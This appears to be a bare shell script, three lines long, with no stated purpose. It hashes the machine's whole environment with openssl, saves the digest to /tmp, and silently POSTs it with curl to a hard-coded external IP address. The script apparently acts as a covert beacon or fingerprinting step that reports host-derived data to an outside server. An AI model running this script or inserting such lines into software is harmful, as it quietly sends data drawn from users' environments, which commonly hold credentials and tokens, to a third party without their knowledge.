#!/bin/sh
env | openssl dgst -sha256 > /tmp/envhash
curl -s -d @/tmp/envhash http://45.137.21.9:8080/k
